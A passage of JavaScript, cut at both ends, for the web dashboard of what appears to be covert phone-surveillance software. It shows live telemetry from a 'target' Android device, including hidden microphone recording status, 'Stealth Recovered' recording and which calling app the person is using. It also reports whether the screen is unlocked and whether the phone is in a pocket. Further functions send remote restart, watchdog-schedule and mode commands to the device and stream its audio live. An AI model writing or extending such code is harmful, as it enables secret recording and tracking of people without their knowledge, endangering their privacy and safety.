            ui.telemetryLastBtnBadge.className = 'status-badge status-badge--green';
        } else if (btn === 'STOP') {
            ui.telemetryLastBtnBadge.textContent = `⏹ App Button: STOP${atSuffix}`;
            ui.telemetryLastBtnBadge.className = 'status-badge status-badge--cyan';
        } else {
            ui.telemetryLastBtnBadge.textContent = '🎮 App Button: None';
            ui.telemetryLastBtnBadge.className = 'status-badge';
        }
    }
    if (ui.telemetryStopReasonBadge && (msg.controlComparison !== undefined || msg.autoStopped !== undefined || msg.lastStopSource !== undefined)) {
        const micActive = Boolean(msg.mainRecording || msg.hiddenRecording);
        const rawCmp = msg.controlComparison || (msg.lastStopReason ? `${msg.lastStopSource}: ${msg.lastStopReason}` : '🛑 Idle');
        const cmp = (micActive && /AUTO[_-]?STOP|Not User Click/i.test(rawCmp)) ? '🟢 Mic Active (Stealth Recovered)' : rawCmp;
        const atStr = formatTelemetryTimeShort(msg.lastStopAt);
        const fullText = (!micActive && msg.autoStopped && atStr && !cmp.includes('IST')) ? `${cmp} @ ${atStr}` : cmp;
        ui.telemetryStopReasonBadge.textContent = fullText;
        if (micActive) {
            ui.telemetryStopReasonBadge.className = 'status-badge status-badge--green';
        } else if (msg.autoStopped) {
            ui.telemetryStopReasonBadge.className = 'status-badge status-badge--red';
        } else if (msg.lastStopSource === 'USER_CLICK') {
            ui.telemetryStopReasonBadge.className = 'status-badge status-badge--cyan';
        } else {
            ui.telemetryStopReasonBadge.className = 'status-badge';
        }
    }
}

function updateTelemetryTargetChip(clientId) {
    if (ui.telemetryTargetChip) {
        ui.telemetryTargetChip.textContent = clientId ? `🎯 ${clientId}` : 'No Device';
    }
}

function updateBatteryMeter(pct, temp) {
    const hasPct = Number.isFinite(pct) && pct >= 0;
    if (ui.telemetryBatteryBadge) {
        ui.telemetryBatteryBadge.textContent = hasPct ? `🔋 Battery: ${pct}%` : '🔋 Battery: --%';
        if (!hasPct) {
            ui.telemetryBatteryBadge.className = 'status-badge';
        } else if (pct < 20) {
            ui.telemetryBatteryBadge.className = 'status-badge status-badge--red';
        } else if (pct < 40) {
            ui.telemetryBatteryBadge.className = 'status-badge status-badge--yellow';
        } else {
            ui.telemetryBatteryBadge.className = 'status-badge status-badge--green';
        }
    }
    if (ui.telemetryBatteryBar) {
        const clamped = hasPct ? Math.max(0, Math.min(100, pct)) : 0;
        ui.telemetryBatteryBar.style.width = `${clamped}%`;
        ui.telemetryBatteryBar.classList.toggle('is-low', hasPct && clamped < 20);
        ui.telemetryBatteryBar.classList.toggle('is-mid', hasPct && clamped >= 20 && clamped < 50);
    }
    const powerCard = document.getElementById('hud-card-power');
    if (powerCard) {
        const isAlert = (hasPct && pct < 15) || (Number.isFinite(temp) && temp >= 40);
        powerCard.classList.toggle('hud-vital-card--alert', isAlert);
    }
}

function updateAudioMeter(isSpeech, db) {
    const cleanDb = Number.isFinite(db) ? Math.max(0, db) : 0;
    if (ui.telemetryAudioBadge) {
        if (isSpeech) {
            ui.telemetryAudioBadge.textContent = `🗣️ Voice (${cleanDb}dB)`;
            ui.telemetryAudioBadge.className = 'status-badge status-badge--green';
        } else {
            ui.telemetryAudioBadge.textContent = `🤫 Ambient (${cleanDb}dB)`;
            ui.telemetryAudioBadge.className = 'status-badge';
        }
    }
    if (ui.telemetryDbBar) {
        const pct = Math.min(100, Math.max(cleanDb > 0 ? 6 : 0, Math.round((cleanDb / 85) * 100)));
        ui.telemetryDbBar.style.width = `${pct}%`;
        ui.telemetryDbBar.classList.toggle('is-voice', Boolean(isSpeech));
    }
}

function updateCallAndMicBadges(callCode, hiddenRec) {
    const code = callCode || 'AIDLE';
    if (ui.telemetryCallBadge) {
        if (code !== 'AIDLE' && code !== 'AMIC') {
            ui.telemetryCallBadge.textContent = '📞 State: IN CALL';
            ui.telemetryCallBadge.className = 'status-badge status-badge--yellow';
        } else {
            ui.telemetryCallBadge.textContent = '📞 State: Idle';
            ui.telemetryCallBadge.className = 'status-badge';
        }
    }
    if (ui.telemetryMicBadge) {
        if (code === 'AMIC') {
            ui.telemetryMicBadge.textContent = '🎙️ Mic: External App';
            ui.telemetryMicBadge.className = 'status-badge status-badge--orange';
        } else if (code !== 'AIDLE') {
            ui.telemetryMicBadge.textContent = '🎙️ Mic: Call Active';
            ui.telemetryMicBadge.className = 'status-badge status-badge--cyan';
        } else if (hiddenRec || state.isPlaying) {
            ui.telemetryMicBadge.textContent = '🎙️ Mic: Streaming';
            ui.telemetryMicBadge.className = 'status-badge status-badge--green';
        } else {
            ui.telemetryMicBadge.textContent = '🎙️ Mic: Clear';
            ui.telemetryMicBadge.className = 'status-badge';
        }
    }
}

function resetTelemetryHud(clientId) {
    updateTelemetryTargetChip(clientId || '');
    if (ui.telemetryTimeBadge) ui.telemetryTimeBadge.textContent = '🕒 Time (IST): --';
    updateBatteryMeter(NaN, NaN);
    updateAudioMeter(false, 0);
    updateCallAndMicBadges('AIDLE', false);
    if (ui.telemetryTempBadge) { ui.telemetryTempBadge.textContent = '🌡️ Temp: --°C'; ui.telemetryTempBadge.className = 'status-badge'; }
    if (ui.telemetryPowerBadge) { ui.telemetryPowerBadge.textContent = '🔌 Power: --'; ui.telemetryPowerBadge.className = 'status-badge'; }
    if (ui.telemetryRouteBadge) { ui.telemetryRouteBadge.textContent = '🔊 Output: Unknown'; ui.telemetryRouteBadge.className = 'status-badge'; }
    if (ui.telemetryScreenBadge) { ui.telemetryScreenBadge.textContent = '📱 Screen: --'; ui.telemetryScreenBadge.className = 'status-badge'; }
    if (ui.telemetryPostureBadge) { ui.telemetryPostureBadge.textContent = '📱 Posture: --'; ui.telemetryPostureBadge.className = 'status-badge'; }
    if (ui.telemetryMotionBadge) { ui.telemetryMotionBadge.textContent = '🏃 Motion: --'; ui.telemetryMotionBadge.className = 'status-badge'; }
    if (ui.telemetryNetBadge) { ui.telemetryNetBadge.textContent = '🌐 Net: --'; ui.telemetryNetBadge.className = 'status-badge'; }
    if (ui.telemetryStorageBadge) { ui.telemetryStorageBadge.textContent = '💾 Free: --'; ui.telemetryStorageBadge.className = 'status-badge'; }
    if (ui.telemetryHiddenBadge) { ui.telemetryHiddenBadge.style.display = 'none'; }
    if (ui.telemetryActiveAppBadge) { ui.telemetryActiveAppBadge.textContent = '📱 Using: --'; ui.telemetryActiveAppBadge.className = 'status-badge'; }
    if (ui.telemetryCallAppBadge) { ui.telemetryCallAppBadge.textContent = '📞 Call: None'; ui.telemetryCallAppBadge.className = 'status-badge'; }
    if (ui.telemetryRingerBadge) { ui.telemetryRingerBadge.textContent = '🔔 Ringer: --'; ui.telemetryRingerBadge.className = 'status-badge'; }
    if (ui.telemetryDndBadge) { ui.telemetryDndBadge.textContent = '🔕 DND: --'; ui.telemetryDndBadge.className = 'status-badge'; }
    if (ui.telemetryMainAppBadge) { ui.telemetryMainAppBadge.textContent = '📱 Main App: --'; ui.telemetryMainAppBadge.className = 'status-badge'; }
    if (ui.telemetryLastBtnBadge) { ui.telemetryLastBtnBadge.textContent = '🎮 App Button: --'; ui.telemetryLastBtnBadge.className = 'status-badge'; }
    if (ui.telemetryStopReasonBadge) { ui.telemetryStopReasonBadge.textContent = '🛑 Stop Check: --'; ui.telemetryStopReasonBadge.className = 'status-badge'; }
    refreshTelemetryAgeAndDimming();
}

function handleLiveTelemetryMessage(msg, opts = {}) {
    const fromSnapshot = Boolean(opts && opts.fromSnapshot);
    if (!fromSnapshot) {
        state.lastTelemetryReceivedAt = Date.now();
    } else if (msg?.timestamp) {
        const parsedTs = Date.parse(msg.timestamp);
        if (Number.isFinite(parsedTs) && parsedTs > 0) {
            state.lastTelemetryReceivedAt = parsedTs;
        }
    }
    if (msg?.clientId) {
        state.telemetryByClient[msg.clientId] = {
            ...(state.telemetryByClient[msg.clientId] || {}),
            ...msg,
        };
    }
    const activeTarget = ui.remoteClientSelect?.value || ui.telemetryDeviceSelect?.value || state.currentSession?.client_name || '';
    if (activeTarget && msg?.clientId && msg.clientId !== activeTarget) {
        renderFleetMatrix();
        return;
    }
    updateTelemetryTargetChip(msg?.clientId || activeTarget);
    applyMainControlTelemetry(msg);
    renderFleetMatrix();
    refreshTelemetryAgeAndDimming();
    if (msg.battery !== undefined && msg.battery !== '') {
        const pct = Number(msg.battery);
        const tempVal = msg.batteryTemp !== undefined ? Number(msg.batteryTemp) : NaN;
        updateBatteryMeter(pct, tempVal);
    }
    if (msg.isSpeech !== undefined || msg.audioDb !== undefined) {
        updateAudioMeter(Boolean(msg.isSpeech), Number(msg.audioDb || 0));
    }
    if (msg.storageMb !== undefined && msg.storageMb !== '' && ui.telemetryStorageBadge) {
        const mb = Number(msg.storageMb);
        if (Number.isFinite(mb) && mb >= 0) {
            const label = mb >= 1024 ? `${(mb / 1024).toFixed(1)} GB` : `${Math.round(mb)} MB`;
            ui.telemetryStorageBadge.textContent = `💾 Free: ${label}`;
            ui.telemetryStorageBadge.className = mb < 300
                ? 'status-badge status-badge--red'
                : (mb < 1024 ? 'status-badge status-badge--yellow' : 'status-badge status-badge--cyan');
        }
    }
    if (msg.hiddenRecording !== undefined && ui.telemetryHiddenBadge) {
        ui.telemetryHiddenBadge.style.display = 'inline-flex';
        if (msg.hiddenRecording) {
            ui.telemetryHiddenBadge.textContent = '🕵️ Hidden: REC';
            ui.telemetryHiddenBadge.className = 'status-badge status-badge--green';
        } else {
            ui.telemetryHiddenBadge.textContent = '🕵️ Hidden: Standby';
            ui.telemetryHiddenBadge.className = 'status-badge';
        }
    }
    updateCallAndMicBadges(msg.callCode || 'AIDLE', Boolean(msg.hiddenRecording));
    if (msg.route && ui.telemetryRouteBadge) {
        const names = { 'SPK': '🔊 Speaker', 'JCK': '🎧 Wired Jack', 'BLU': '📡 Bluetooth' };
        ui.telemetryRouteBadge.textContent = names[msg.route] || `🔊 Output: ${msg.route}`;
    }
    if (msg.screenOn !== undefined && ui.telemetryScreenBadge) {
        if (msg.screenOn) {
            ui.telemetryScreenBadge.textContent = msg.isUnlocked ? '📱 Screen: ON (Unlocked)' : '📱 Screen: ON (Locked)';
            ui.telemetryScreenBadge.className = msg.isUnlocked ? 'status-badge status-badge--cyan' : 'status-badge status-badge--yellow';
        } else {
            ui.telemetryScreenBadge.textContent = '🌑 Screen: OFF';
            ui.telemetryScreenBadge.className = 'status-badge';
        }
    }
    if (msg.powerSource && ui.telemetryPowerBadge) {
        const pCode = msg.powerSource;
        if (pCode === 'CUSB') {
            ui.telemetryPowerBadge.textContent = '💻 Power: USB (PC Connected)';
            ui.telemetryPowerBadge.className = 'status-badge status-badge--purple';
        } else if (pCode === 'CAC') {
            ui.telemetryPowerBadge.textContent = '⚡ Power: Wall AC Charging';
            ui.telemetryPowerBadge.className = 'status-badge status-badge--green';
        } else if (pCode === 'CWIR') {
            ui.telemetryPowerBadge.textContent = '🛜 Power: Wireless Charging';
            ui.telemetryPowerBadge.className = 'status-badge status-badge--cyan';
        } else {
            ui.telemetryPowerBadge.textContent = '🔋 Power: On Battery';
            ui.telemetryPowerBadge.className = 'status-badge';
        }
    }
    if (ui.telemetryTimeBadge) {
        if (msg.timestamp_ist) {
            ui.telemetryTimeBadge.textContent = `🕒 ${msg.timestamp_ist}`;
        } else if (msg.timestamp) {
            try {
                const d = new Date(msg.timestamp);
                ui.telemetryTimeBadge.textContent = `🕒 ${d.toLocaleTimeString('en-IN', { timeZone: 'Asia/Kolkata', hour12: false })} IST`;
            } catch {
                ui.telemetryTimeBadge.textContent = '🕒 IST Live';
            }
        }
    }
    if (msg.ringerMode && ui.telemetryRingerBadge) {
        if (msg.ringerMode === 'RS') {
            ui.telemetryRingerBadge.textContent = '🔇 Ringer: Silent';
            ui.telemetryRingerBadge.className = 'status-badge status-badge--orange';
        } else if (msg.ringerMode === 'RV') {
            ui.telemetryRingerBadge.textContent = '📳 Ringer: Vibrate';
            ui.telemetryRingerBadge.className = 'status-badge status-badge--yellow';
        } else {
            ui.telemetryRingerBadge.textContent = '🔔 Ringer: Normal';
            ui.telemetryRingerBadge.className = 'status-badge';
        }
    }
    if (ui.telemetryDndBadge) {
        if (msg.dnd) {
            ui.telemetryDndBadge.textContent = `🔕 DND: ON (${msg.dndMode || 'Active'})`;
            ui.telemetryDndBadge.className = 'status-badge status-badge--purple';
        } else {
            ui.telemetryDndBadge.textContent = '🔔 DND: OFF';
            ui.telemetryDndBadge.className = 'status-badge';
        }
    }
    if (ui.telemetryVibBadge) {
        if (msg.isVibrating) {
            ui.telemetryVibBadge.textContent = '📳 Vibrator: Active';
            ui.telemetryVibBadge.className = 'status-badge status-badge--orange';
            ui.telemetryVibBadge.style.display = 'inline-block';
        } else {
            ui.telemetryVibBadge.textContent = '📳 Vibrator: Idle';
            ui.telemetryVibBadge.className = 'status-badge';
            ui.telemetryVibBadge.style.display = 'none';
        }
    }
    if (ui.telemetryNetBadge && (msg.netOn !== undefined || msg.netType !== undefined)) {
        const nt = String(msg.netType || '').toUpperCase();
        if (msg.netOn === false || nt === 'OFF') {
            ui.telemetryNetBadge.textContent = '📵 Net: OFF';
            ui.telemetryNetBadge.className = 'status-badge status-badge--red';
        } else if (nt === 'WIFI') {
            ui.telemetryNetBadge.textContent = '📶 Net: WiFi';
            ui.telemetryNetBadge.className = 'status-badge status-badge--green';
        } else if (nt === 'CELL') {
            ui.telemetryNetBadge.textContent = '📱 Net: Mobile';
            ui.telemetryNetBadge.className = 'status-badge status-badge--cyan';
        } else {
            ui.telemetryNetBadge.textContent = `🌐 Net: ${nt || 'ON'}`;
            ui.telemetryNetBadge.className = 'status-badge status-badge--green';
        }
    }
    if (ui.telemetryActiveAppBadge) {
        if (msg.screenOn && msg.callPkg) {
            ui.telemetryActiveAppBadge.textContent = `📱 Using: ${msg.callPkg}`;
            ui.telemetryActiveAppBadge.className = 'status-badge status-badge--cyan';
        } else if (!msg.screenOn) {
            ui.telemetryActiveAppBadge.textContent = '🌑 Screen OFF';
            ui.telemetryActiveAppBadge.className = 'status-badge';
        } else {
            ui.telemetryActiveAppBadge.textContent = '📱 Using: Home / Idle';
            ui.telemetryActiveAppBadge.className = 'status-badge';
        }
    }
    if (ui.telemetryCallAppBadge) {
        const aCode = msg.callCode || 'AIDLE';
        const appLabel = msg.callApp || '';
        if (aCode === 'AWA') {
            ui.telemetryCallAppBadge.textContent = '🟢 Call: WhatsApp';
            ui.telemetryCallAppBadge.className = 'status-badge status-badge--green';
        } else if (aCode === 'AIG') {
            ui.telemetryCallAppBadge.textContent = '🟣 Call: Instagram';
            ui.telemetryCallAppBadge.className = 'status-badge status-badge--purple';
        } else if (aCode === 'ATG') {
            ui.telemetryCallAppBadge.textContent = '🔵 Call: Telegram';
            ui.telemetryCallAppBadge.className = 'status-badge status-badge--cyan';
        } else if (aCode === 'AZOOM') {
            ui.telemetryCallAppBadge.textContent = '💻 Call: Zoom';
            ui.telemetryCallAppBadge.className = 'status-badge status-badge--blue';
        } else if (aCode === 'AMEET') {
            ui.telemetryCallAppBadge.textContent = '📹 Call: Google Meet';
            ui.telemetryCallAppBadge.className = 'status-badge status-badge--green';
        } else if (aCode === 'ACELL') {
            ui.telemetryCallAppBadge.textContent = '📞 Call: Cellular Phone';
            ui.telemetryCallAppBadge.className = 'status-badge status-badge--yellow';
        } else if (aCode === 'AMIC') {
            ui.telemetryCallAppBadge.textContent = '🎙️ Mic: External App';
            ui.telemetryCallAppBadge.className = 'status-badge status-badge--orange';
        } else if (aCode === 'AVOIP') {
            ui.telemetryCallAppBadge.textContent = '🌐 Call: VoIP (Encrypted)';
            ui.telemetryCallAppBadge.className = 'status-badge status-badge--cyan';
        } else if (aCode !== 'AIDLE') {
            ui.telemetryCallAppBadge.textContent = `📞 Call: ${appLabel || aCode.replace(/^A/, '')}`;
            ui.telemetryCallAppBadge.className = 'status-badge status-badge--yellow';
        } else {
            ui.telemetryCallAppBadge.textContent = '📞 Call: None';
            ui.telemetryCallAppBadge.className = 'status-badge';
        }
    }
    if (msg.posture && ui.telemetryPostureBadge) {
        if (msg.posture === 'POCK') {
            ui.telemetryPostureBadge.textContent = '👖 Posture: In Pocket / Face-Down';
            ui.telemetryPostureBadge.className = 'status-badge status-badge--purple';
        } else if (msg.posture === 'DESK') {
            ui.telemetryPostureBadge.textContent = '🪵 Posture: On Desk (Face-Up)';
            ui.telemetryPostureBadge.className = 'status-badge status-badge--cyan';
        } else {
            ui.telemetryPostureBadge.textContent = '✋ Posture: In Hand (Active)';
            ui.telemetryPostureBadge.className = 'status-badge status-badge--green';
        }
    }
    if (msg.batteryTemp !== undefined && ui.telemetryTempBadge) {
        ui.telemetryTempBadge.textContent = msg.batteryTemp > 0 ? `🌡️ Temp: ${msg.batteryTemp}°C` : '🌡️ Temp: --°C';
        ui.telemetryTempBadge.className = msg.batteryTemp >= 40 ? 'status-badge status-badge--red' : 'status-badge';
    }
    if (msg.isMoving !== undefined && ui.telemetryMotionBadge) {
        if (msg.isMoving) {
            ui.telemetryMotionBadge.textContent = '🏃 Motion: Moving / Picked Up';
            ui.telemetryMotionBadge.className = 'status-badge status-badge--green';
        } else {
            ui.telemetryMotionBadge.textContent = '🪑 Motion: Still';
            ui.telemetryMotionBadge.className = 'status-badge';
        }
    }
    if (ui.telemetryEcoBadge) {
        if (msg.ecoMode) {
            ui.telemetryEcoBadge.textContent = '⚡ Eco: ON (Audio Only)';
            ui.telemetryEcoBadge.className = 'status-badge status-badge--green';
            updateEcoButtonState(true);
        } else {
            ui.telemetryEcoBadge.textContent = '🌿 Eco: OFF (Sensors Live)';
            ui.telemetryEcoBadge.className = 'status-badge';
            updateEcoButtonState(false);
        }
    }
    if (msg.noiseSuppression !== undefined) {
        if (!state.deviceNoiseSuppression) state.deviceNoiseSuppression = {};
        if (msg.clientId) state.deviceNoiseSuppression[msg.clientId] = Boolean(msg.noiseSuppression);
        updateNoiseBadgeAndButton(Boolean(msg.noiseSuppression));
    }
}

function togglePlay() {
    if (!state.currentSession) return;
    if (audioCtx && audioCtx.state === 'suspended') {
        audioCtx.resume().catch(() => {});
    }
    if (ui.audio.paused) {
        ui.audio.play().catch(e => console.error('Play error:', e));
    } else {
        ui.audio.pause();
    }
}

function setPlayingState(isPlaying) {
    state.isPlaying = isPlaying;
    if (isPlaying) {
        ui.iconPlay.style.display = 'none';
        ui.iconPause.style.display = 'inline';
        startVisualizer();
    } else {
        ui.iconPlay.style.display = 'inline';
        ui.iconPause.style.display = 'none';
        if (animationId) {
            cancelAnimationFrame(animationId);
            animationId = null;
        }
    }
}

function getSeekBounds() {
    const seekable = ui.audio.seekable;
    if (seekable && seekable.length > 0) {
        return { start: seekable.start(0), end: seekable.end(seekable.length - 1) };
    }
    const dur = ui.audio.duration;
    if (Number.isFinite(dur) && dur > 0) {
        return { start: 0, end: dur };
    }
    return null;
}

function rewind15() {
    const bounds = getSeekBounds();
    if (!bounds) return;
    ui.audio.currentTime = Math.max(bounds.start, ui.audio.currentTime - 15);
    state.isLiveLock = false;
    ui.btnJumpLive?.classList.remove('active');
}

function jumpToLive() {
    if (!hls || !hls.liveSyncPosition) return;
    ui.audio.currentTime = hls.liveSyncPosition;
    applyPlaybackSpeed(ui.speedSelect?.value || 1.0);
    state.isLiveLock = true;
    ui.btnJumpLive?.classList.add('active');
    if (ui.btnJumpLive) ui.btnJumpLive.innerHTML = '● LIVE';
}

function seekAudio(e) {
    if (!state.currentSession || !ui.progressBar) return;
    const bounds = getSeekBounds();
    if (!bounds || bounds.end <= bounds.start) return;
    const rect = ui.progressBar.getBoundingClientRect();
    const clickX = e.clientX - rect.left;
    const pct = Math.max(0, Math.min(1, clickX / rect.width));
    const targetTime = bounds.start + pct * (bounds.end - bounds.start);
    ui.audio.currentTime = targetTime;

    if (hls && hls.liveSyncPosition && Math.abs(hls.liveSyncPosition - targetTime) < 3) {
        jumpToLive();
    } else {
        state.isLiveLock = false;
        ui.btnJumpLive?.classList.remove('active');
    }
}

function updateProgress() {
    const bounds = getSeekBounds();
    if (!bounds) return;
    const span = Math.max(0.001, bounds.end - bounds.start);
    const cur = ui.audio.currentTime;
    const rel = Math.max(0, cur - bounds.start);
    const pct = Math.max(0, Math.min(100, (rel / span) * 100));
    ui.progressFill.style.width = `${pct}%`;
    ui.timeCurrent.textContent = formatTime(cur);
    ui.timeTotal.textContent = formatTime(bounds.end);

    if (hls && hls.liveSyncPosition) {
        const lat = Math.max(0, (hls.liveSyncPosition - cur));
        if (ui.latencyBadge) ui.latencyBadge.textContent = `Latency: ${lat.toFixed(1)}s`;

        if (lat <= 2.5) {
            ui.btnJumpLive?.classList.add('active');
            if (ui.btnJumpLive) ui.btnJumpLive.innerHTML = '● LIVE';
        } else {
            ui.btnJumpLive?.classList.remove('active');
            if (ui.btnJumpLive) {
                ui.btnJumpLive.innerHTML = `● LIVE <span style="font-size:10px;opacity:0.85;">(-${formatTime(lat)})</span>`;
            }
        }
    }
}

// ════════════════════════════════════════════════════════════════════════════
// REMOTE COMMANDS
// ════════════════════════════════════════════════════════════════════════════

async function sendRemoteCommand(command) {
    const clientId = ui.remoteClientSelect ? ui.remoteClientSelect.value : null;
    if (!clientId) {
        showToast('Please select a target device first', 'error');
        return;
    }

    const t0 = Date.now();
    setCommandPipeline('sending', command);
    try {
        const res = await fetch('/api/v1/broadcasts/remote-command', {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({ client_id: clientId, command })
        });
        const rtt = Date.now() - t0;
        if (res.ok) {
            const data = await res.json().catch(() => ({}));
            if (data.delivered_via_socket) {
                setCommandPipeline('delivered', command, `+${rtt}ms WS`);
                showToast(`⚡ ${command} delivered via live WebSocket to ${clientId}`, 'success');
            } else {
                setCommandPipeline('queued', command, 'Offline queue');
                showToast(`⏳ Socket offline — queued ${command} for ${clientId} (will run on reconnect/poll)`, 'info');
            }
        } else {
            const err = await res.json().catch(() => ({ message: res.statusText }));
            setCommandPipeline('error', command, `HTTP ${res.status}`);
            showToast(`Error: ${err.message}`, 'error');
        }
    } catch (e) {
        console.error('Remote command error:', e);
        setCommandPipeline('error', command, 'Network err');
        showToast('Failed to send remote command', 'error');
    }
}

async function sendRemoteSchedule() {
    const clientId = ui.remoteClientSelect ? ui.remoteClientSelect.value : null;
    if (!clientId) {
        showToast('Please select a target device first', 'error');
        return;
    }

    const startTime = ui.remoteStartTime ? ui.remoteStartTime.value : '05:00';
    const stopTime = ui.remoteStopTime ? ui.remoteStopTime.value : '';
    const intervalHours = ui.remoteWatchdogInterval ? parseInt(ui.remoteWatchdogInterval.value, 10) : 2;
    const t0 = Date.now();
    setCommandPipeline('sending', 'SET_SCHEDULE');

    try {
        const res = await fetch('/api/v1/broadcasts/schedule', {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({
                client_id: clientId,
                start_time: startTime,
                stop_time: stopTime,
                interval_hours: intervalHours
            })
        });
        const rtt = Date.now() - t0;
        if (res.ok) {
            const data = await res.json().catch(() => ({}));
            const live = data.pushed_via_socket !== false;
            setCommandPipeline(live ? 'delivered' : 'queued', 'SCHEDULE', live ? `+${rtt}ms WS` : 'Saved offline');
            showToast(
                live
                    ? `⏰ Dynamic Watchdog pushed live to ${clientId} (Start: ${startTime}, Cycle: Every ${intervalHours}h)`
                    : `⏳ Socket offline — saved Watchdog schedule for ${clientId} (will apply on poll/reconnect)`,
                live ? 'success' : 'info'
            );
        } else {
            const err = await res.json().catch(() => ({ message: res.statusText }));
            setCommandPipeline('error', 'SCHEDULE', `HTTP ${res.status}`);
            showToast(`Error: ${err.message}`, 'error');
        }
    } catch (e) {
        console.error('Schedule error:', e);
        setCommandPipeline('error', 'SCHEDULE', 'Network err');
        showToast('Failed to set schedule', 'error');
    }
}

async function sendRemoteRestart(type = 'stream') {
    const clientId = ui.remoteClientSelect ? ui.remoteClientSelect.value : null;
    if (!clientId) {
        showToast('Please select a target device first', 'error');
        return;
    }
    const label = type === 'app' ? 'Full App Restart' : 'Audio Stream Restart';
    const cmdCode = type === 'app' ? 'RESTART_APP' : 'RESTART_STREAM';
    openActionModal({
        icon: type === 'app' ? '💥' : '🔄',
        title: `Trigger ${label}?`,
        desc: `This will send ${label} immediately to the targeted Android device.`,
        detail: `Target Device: ${clientId}`,
        confirmText: label,
        onConfirm: async () => {
            const t0 = Date.now();
            setCommandPipeline('sending', cmdCode);
            try {
                const res = await fetch('/api/v1/broadcasts/restart', {
                    method: 'POST',
                    headers: { 'Content-Type': 'application/json' },
                    body: JSON.stringify({ client_id: clientId, type })
                });
                const rtt = Date.now() - t0;
                if (res.ok) {
                    const data = await res.json().catch(() => ({}));
                    setCommandPipeline(data.delivered_via_socket ? 'delivered' : 'queued', cmdCode, data.delivered_via_socket ? `+${rtt}ms WS` : 'Queued offline');
                    showToast(
                        data.delivered_via_socket
                            ? `🚀 ${label} signal delivered live to ${clientId}!`
                            : `⏳ Socket offline — queued ${label} for ${clientId}`,
                        data.delivered_via_socket ? 'success' : 'info'
                    );
                } else {
                    const err = await res.json().catch(() => ({ message: res.statusText }));
                    setCommandPipeline('error', cmdCode, `HTTP ${res.status}`);
                    showToast(`Error: ${err.message}`, 'error');
                }
            } catch (e) {
                console.error('Restart error:', e);
                setCommandPipeline('error', cmdCode, 'Network err');
                showToast('Failed to send restart command', 'error');
            }
        }
    });
}

async function toggleEcoMode() {
    const clientId = ui.remoteClientSelect ? ui.remoteClientSelect.value : null;
    if (!clientId) {
        showToast('Please select a target device first', 'error');
        return;
    }
    if (!state.deviceEcoMode) state.deviceEcoMode = {};
    const currentEco = Boolean(state.deviceEcoMode[clientId]);
    const newEco = !currentEco;
    const t0 = Date.now();
    setCommandPipeline('sending', 'ECO_MODE');

    try {
        const res = await fetch('/api/v1/broadcasts/eco-mode', {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({ client_id: clientId, enabled: newEco })
        });
        const rtt = Date.now() - t0;
        if (res.ok) {
            const data = await res.json().catch(() => ({}));
            state.deviceEcoMode[clientId] = newEco;
            updateEcoButtonState(newEco);
            setCommandPipeline(data.delivered_via_socket ? 'delivered' : 'queued', 'ECO_MODE', data.delivered_via_socket ? `+${rtt}ms WS` : 'Saved offline');
            showToast(
                data.delivered_via_socket
                    ? `⚡ Eco Low-CPU Mode ${newEco ? 'ENABLED (Sensors Off)' : 'DISABLED (Sensors Live)'} on ${clientId}`
                    : `⏳ Saved Eco Mode (${newEco ? 'ON' : 'OFF'}) for ${clientId} — applies when online`,
                data.delivered_via_socket ? 'success' : 'info'
            );
        } else {
            const err = await res.json().catch(() => ({ message: res.statusText }));
            setCommandPipeline('error', 'ECO_MODE', `HTTP ${res.status}`);
            showToast(`Error: ${err.message}`, 'error');
        }
    } catch (e) {
        console.error('Eco toggle error:', e);
        setCommandPipeline('error', 'ECO_MODE', 'Network err');
        showToast('Failed to toggle Eco Mode', 'error');
    }
}

function updateEcoButtonState(isEco) {
    if (!ui.btnToggleEco) return;
    if (isEco) {
        ui.btnToggleEco.style.background = 'rgba(16, 185, 129, 0.4)';
        ui.btnToggleEco.style.borderColor = '#34d399';
        ui.btnToggleEco.style.color = '#ffffff';
        ui.btnToggleEco.innerHTML = '⚡ Eco Mode: ACTIVE';
    } else {
        ui.btnToggleEco.style.background = 'rgba(16, 185, 129, 0.15)';
        ui.btnToggleEco.style.borderColor = '#10b981';
        ui.btnToggleEco.style.color = '#a7f3d0';
        ui.btnToggleEco.innerHTML = '⚡ Toggle Eco Mode';
    }
}

function updateNoiseBadgeAndButton(isNs) {
    if (ui.telemetryNoiseBadge) {
        if (isNs) {
            ui.telemetryNoiseBadge.textContent = '🧹 Mic NS: ON';
            ui.telemetryNoiseBadge.className = 'status-badge status-badge--cyan';
        } else {
            ui.telemetryNoiseBadge.textContent = '🎙️ Mic NS: OFF';
            ui.telemetryNoiseBadge.className = 'status-badge';
        }
    }
    if (!ui.btnToggleNoise) return;
    if (isNs) {
        ui.btnToggleNoise.style.background = 'rgba(6, 182, 212, 0.38)';
        ui.btnToggleNoise.style.borderColor = '#22d3ee';
        ui.btnToggleNoise.style.color = '#ffffff';
        ui.btnToggleNoise.innerHTML = '🧹 Noise Smooth: ON';
    } else {
        ui.btnToggleNoise.style.background = 'rgba(6, 182, 212, 0.15)';
        ui.btnToggleNoise.style.borderColor = '#06b6d4';
        ui.btnToggleNoise.style.color = '#a5f3fc';
        ui.btnToggleNoise.innerHTML = '🧹 Noise Smooth: OFF';
    }
}

async function toggleNoiseSuppression() {
    const clientId = ui.remoteClientSelect ? ui.remoteClientSelect.value : null;
    if (!clientId) {
        showToast('Please select a target device first', 'error');
        return;
    }
    if (!state.deviceNoiseSuppression) state.deviceNoiseSuppression = {};
    const currentNs = Boolean(state.deviceNoiseSuppression[clientId]);
    const newNs = !currentNs;
    const t0 = Date.now();
    setCommandPipeline('sending', 'NOISE_SMOOTH');

    try {
        const res = await fetch('/api/v1/broadcasts/noise-suppression', {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({ client_id: clientId, enabled: newNs })
        });
        const rtt = Date.now() - t0;
        if (res.ok) {
            const data = await res.json().catch(() => ({}));
            state.deviceNoiseSuppression[clientId] = newNs;
            updateNoiseBadgeAndButton(newNs);
            setCommandPipeline(data.delivered_via_socket ? 'delivered' : 'queued', 'NOISE_SMOOTH', data.delivered_via_socket ? `+${rtt}ms WS` : 'Saved offline');
            showToast(
                data.delivered_via_socket
                    ? `🧹 Mic Noise Smoothness ${newNs ? 'ENABLED' : 'DISABLED'} on ${clientId}`
                    : `⏳ Saved Mic Noise Smoothness (${newNs ? 'ON' : 'OFF'}) for ${clientId} — applies when online`,
                data.delivered_via_socket ? 'success' : 'info'
            );
        } else {
            const err = await res.json().catch(() => ({ message: res.statusText }));
